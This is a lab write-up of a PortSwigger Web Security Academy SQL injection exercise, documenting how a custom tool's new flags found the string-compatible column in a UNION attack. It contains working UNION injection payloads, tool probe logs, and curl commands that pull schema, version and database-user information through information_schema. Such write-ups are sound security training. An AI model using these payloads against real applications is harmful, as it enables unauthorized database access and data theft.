# LAB-22 — PortSwigger Web Security Academy, finding a column containing text

**Target** `https://0a5900ba03c28dd38103b15200a40053.web-security-academy.net/filter?category=Pets`
**Lab objective** — "This lab contains a SQL injection vulnerability in the product
category filter. The results from the query are returned in the application's response, so
you can use a UNION attack to retrieve data from other tables. To construct such an attack,
you first need to determine the number of columns returned by the query. […] The next step
is to identify a column that is compatible with string data. The lab will provide a random
value that you need to make appear within the query results. To solve the lab, perform a
SQL injection UNION attack that returns an additional row containing the value provided."
The value this instance issued was **`yZPgAd`**; the backend is **PostgreSQL 12.22**.
**Transcript** [`../transcripts/LAB-22-portswigger-union-text-column.txt`](../transcripts/LAB-22-portswigger-union-text-column.txt)
**Instance** ephemeral — Academy labs are torn down after a period of inactivity, so the
URL above no longer resolves. Everything below was captured while it was live.

The direct sequel to [LAB-21](LAB-21.md), and the reason `--union-cols` was not the end of
the story. A width proved with `NULL`s carries nothing: `NULL` fits every column type,
which is exactly why it works for counting and exactly why it is useless for moving data.
To carry a value out you need a column whose type accepts a string, and this lab is built
to make that distinction unavoidable — it hands you a token and grades on whether the token
appears in the page.

`sqlex` could not answer that question, so this lab added `--union-char`.

**Unlike LAB-21, the tool solved this one itself.** The instance read `Not solved` when the
run started and `Solved` when it finished, and no UNION payload from any other source had
touched it. Nothing here is a manual probe that the tool merely reproduced afterwards.

## The injection point

Structurally identical to LAB-21 — a category filter concatenated into a `WHERE` clause,
errors surfacing as HTTP 500:

| request | status | bytes |
| --- | --- | --- |
| `category=Pets` | 200 | 5100 |
| `category=Pets'` | 500 | 2572 |
| `category=Pets'--` | 200 | 5099 |
| `category=Pets' AND 1=1--` | 200 | 5107 |
| `category=Pets' AND 1=2--` | 200 | 4038 |

## The run

```sh
sqlex -u ".../filter?category=Pets" -b --flush-session -t B --threads 8 -v 2 \
      --union-char --union-value 'yZPgAd'
```

`--union-char` implies `--union-cols`, so one command does both steps. `--union-value` pins
the probe string to the token the lab issued — which is what makes the request that
*identifies* the column the same request that *solves* the lab.

## Result

```
[SUCCESS] 'category' is vulnerable
  Backend  : PostgreSQL
  Technique: boolean-based blind
  Payload  : ' AND 03593=3593-- wXyW

  [PROBE] ' UNION SELECT NULL-- wXyW                     HTTP 500   2572 bytes  rejected (HTTP 500)
  [PROBE] ' UNION SELECT NULL,NULL-- wXyW                HTTP 500   2572 bytes  rejected (HTTP 500)
  [PROBE] ' UNION SELECT NULL,NULL,NULL-- wXyW           HTTP 200   5191 bytes  accepted
  [PROBE] ' ORDER BY 3-- wXyW                            HTTP 200   5115 bytes  accepted
  [PROBE] ' ORDER BY 4-- wXyW                            HTTP 500   2572 bytes  rejected (HTTP 500)
[INFO] query returns 3 columns
[INFO] confirmed by both ramps: UNION SELECT padding = 3, highest in-range ORDER BY ordinal = 3

  [PROBE] col 1  ' UNION SELECT 'yZPgAd',NULL,NULL-- wXyW    HTTP 500   2572 bytes  rejected (HTTP 500)
  [PROBE] col 2  ' UNION SELECT NULL,'yZPgAd',NULL-- wXyW    HTTP 200   5249 bytes  visible
  [PROBE] col 3  ' UNION SELECT NULL,NULL,'yZPgAd'-- wXyW    HTTP 500   5479 bytes  rejected (HTTP 500)
[INFO] column 2 carries string data (value 'yZPgAd' rendered in the response)
[INFO] union payload: ' UNION SELECT NULL,'yZPgAd',NULL-- wXyW

[STATS] 35 requests in 21.1s
```

**Column 2**, and the payload that proves it —
`Pets' UNION SELECT NULL,'yZPgAd',NULL--` — is exactly what the lab asks for: an additional
row containing the provided value. 35 requests, 21 seconds, from a cold start with no hints.

### Parsed is not the same as visible

The probe sorts each position into one of three outcomes, and the middle one is the reason
this is not a one-line feature:

| Outcome | Meaning |
| --- | --- |
| `visible` | the query parsed **and** the value came back in the body — usable |
| `parsed` | the column's type took the string, but the application never printed it |
| `rejected` | the query did not run: the column is not string-compatible |

PostgreSQL is strict about `UNION` column types, so on this target every wrong position is
a hard 500 and `parsed` never occurs. That makes it a poor test of the distinction, which
is why the transcript also runs the local MySQL lab from [LAB-01](LAB-01.md), whose query
is known exactly:

```sql
SELECT id,name,category,price FROM products WHERE id = <injection> AND released=1
```

```
  [PROBE] col 1   UNION SELECT 'qJqyrq',NULL,NULL,NULL--   HTTP 200  248 bytes  parsed (accepted the string but did not render it)
  [PROBE] col 2   UNION SELECT NULL,'qJqyrq',NULL,NULL--   HTTP 200  250 bytes  visible
  [PROBE] col 3   UNION SELECT NULL,NULL,'qJqyrq',NULL--   HTTP 200  250 bytes  visible
  [PROBE] col 4   UNION SELECT NULL,NULL,NULL,'qJqyrq'--   HTTP 200  250 bytes  visible
[INFO] columns 2, 3, 4 carry string data (value 'qJqyrq' rendered in the response)
[INFO] column 1 accepted the string but was not rendered
```

Two things show up here that PostgreSQL hid. MySQL coerces `UNION` column types freely, so
even `price` — a `DECIMAL` — takes the string; strictness is a property of the back end,
not of the technique. And column 1 is `id`, which the page template does not print: the
query parses, the value really is in the result set, and none of it reaches the response.
A payload built on that column is valid SQL that returns nothing you can see. It is
reported separately and never offered as the answer — checking only "did the query parse"
would have named column 1 first and been wrong in a way that looks right.

The value is stripped out of the echoed payload before the body is searched, for the same
reason it is stripped before error signatures are matched: this application reflects the
injected string back into the page, so a naive `strings.Contains` would call every position
visible.

### Cost

| Run | Requests | Time |
| --- | --- | --- |
| Cold: detection + count + text column (the run that solved it) | 35 | 21.1s |
| Warm session: count + text column, detection replayed | 15 | 9.4s |
| Local MySQL, cold, four columns | 41 | 0.8s |

The text search itself is one request per column — three here — on top of the count's seven.
The rest is detection.

## Ground truth

No database console for a hosted lab, so the check is a hand-driven UNION reading the same
facts a different way. Testing each position with a string *and* with an integer pins the
type from both sides:

```sh
B="https://<instance>.web-security-academy.net"
code() { curl -s -o /dev/null -w '%{http_code}' -G --data-urlencode "category=$1" "$B/filter"; }

for pair in "'x',NULL,NULL|1,NULL,NULL" \
            "NULL,'x',NULL|NULL,1,NULL" \
            "NULL,NULL,'x'|NULL,NULL,1"; do
  s=${pair%|*}; n=${pair#*|}
  echo "string $(code "Pets' UNION SELECT $s--")  int $(code "Pets' UNION SELECT $n--")"
done
```

```
col1   string 500   int 200      <- numeric
col2   string 200   int 500      <- text
col3   string 500   int 200      <- numeric
```

Exactly one text column, in position 2 — which is what `sqlex` reported. The complementary
integer probe matters: it rules out the reading that position 2 is simply the only position
the application renders, by showing that 1 and 3 *do* accept a value, just not a string.

The schema agrees:

```sh
curl -s "$B/filter?category=Pets'+UNION+SELECT+NULL,string_agg(column_name||'='||data_type,',+'),NULL+FROM+information_schema.columns+WHERE+table_name='products'--"
# id=integer, category=character varying, name=character varying, rating=integer,
# price=integer, image=character varying, released=integer, description=character varying

curl -s "$B/filter?category=Pets'+UNION+SELECT+NULL,version(),NULL--"
# PostgreSQL 12.22 (Ubuntu 12.22-0ubuntu0.20.04.4) on x86_64-pc-linux-gnu, compiled by
# gcc (Ubuntu 9.4.0-1ubuntu1~20.04.2) 9.4.0, 64-bit

curl -s "$B/filter?category=Pets'+UNION+SELECT+NULL,current_user||'+|+'||current_schema()||'+|+'||current_database(),NULL--"
# peter | public | academy_labs
```

Eight columns in `products`, of which the query projects three — and only one of those three
is `character varying`. As in LAB-21, the shape of the *query* is not the shape of the
table.

## Solving the lab

The lab grades on the request being made. `--union-value 'yZPgAd'` means the probe for
column 2 *is* the solving request, so there was no separate exploitation step:

```
[INFO] column 2 carries string data (value 'yZPgAd' rendered in the response)
```

```sh
curl -s "$B/" | grep -oE 'is-solved|Congratulations[^<]*'
```

```
Congratulations, you solved the lab!
is-solved
```

The instance was at `Not solved` before the run. This is the first lab in this directory
that `sqlex` solved outright, with no hand-driven step anywhere in the chain.

## What this lab added

No defects this time — the two from LAB-21 were the expensive ones, and with them fixed the
run here was clean from the first attempt. What it added is the second half of the UNION
preparation:

- **`--union-char`** — walk the counted columns, place a string literal in one position at a
  time, and report which positions carry it back into the response. Implies `--union-cols`,
  so a single flag covers both steps.
- **`--union-value`** — pin the probe string rather than generating a token. Needed whenever
  something outside the tool has to recognise the value; this lab is the archetype.
- The default token is **letters only**, deliberately. A digit-leading random token can be
  read as a number by a lenient back end, which would make a numeric column look
  string-compatible — the exact false positive the feature exists to avoid.
- Quotes in a caller-supplied value are escaped by doubling, so `--union-value` cannot break
  out of its own literal and corrupt every probe.

## Why this lab is worth having

LAB-21 measured the shape of the query. This one is the first time the tool put a value of
its own choosing into a query result and read it back out — a UNION payload that carries
something, rather than one that merely parses. It is also the cleanest end-to-end
demonstration in the directory: unknown target, no hints, 35 requests, lab solved, and every
claim in the output confirmed afterwards by a different technique.
